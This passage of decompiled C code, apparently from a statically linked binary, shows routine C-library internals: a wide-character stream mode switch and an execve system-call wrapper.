  puVar3 = (undefined4 *)param_1[0x17];
  uVar4 = puVar3[10];
  *param_1 = *param_1 & 0xfffffeff;
  uVar1 = puVar3[2];
  puVar3[10] = puVar3[1];
  uVar2 = puVar3[8];
  puVar3[1] = uVar4;
  puVar3[2] = uVar2;
  puVar3[8] = uVar1;
  *puVar3 = uVar2;
  return;
}

// ---- _IO_switch_to_wget_mode @ 00042748 ----

undefined4 _IO_switch_to_wget_mode(uint *param_1)

{
  int iVar1;
  uint uVar2;
  uint uVar3;
  uint *puVar4;
  
  puVar4 = (uint *)param_1[0x17];
  uVar3 = puVar4[4];
  if (puVar4[3] < uVar3) {
    iVar1 = (**(code **)(puVar4[0x22] + 0xc))(param_1,0xffffffff);
    if (iVar1 == -1) {
      return 0xffffffff;
    }
    puVar4 = (uint *)param_1[0x17];
    uVar3 = puVar4[4];
  }
  uVar2 = *param_1;
  if ((int)(uVar2 << 0x17) < 0) {
    puVar4[2] = puVar4[9];
  }
  else {
    puVar4[2] = puVar4[6];
    if (puVar4[1] < uVar3) {
      puVar4[1] = uVar3;
    }
  }
  *puVar4 = uVar3;
  puVar4[5] = uVar3;
  puVar4[3] = uVar3;
  *param_1 = uVar2 & 0xfffff7ff;
  return 0;
}

// ---- execve @ 00044570 ----

int execve(char *__path,char **__argv,char **__envp)

{
  int iVar1;
  
  software_interrupt(0);
  if (__path < (char *)0xfffff000) {
    return (int)__path;
  }
  iVar1 = __syscall_error();
  return iVar1;
}
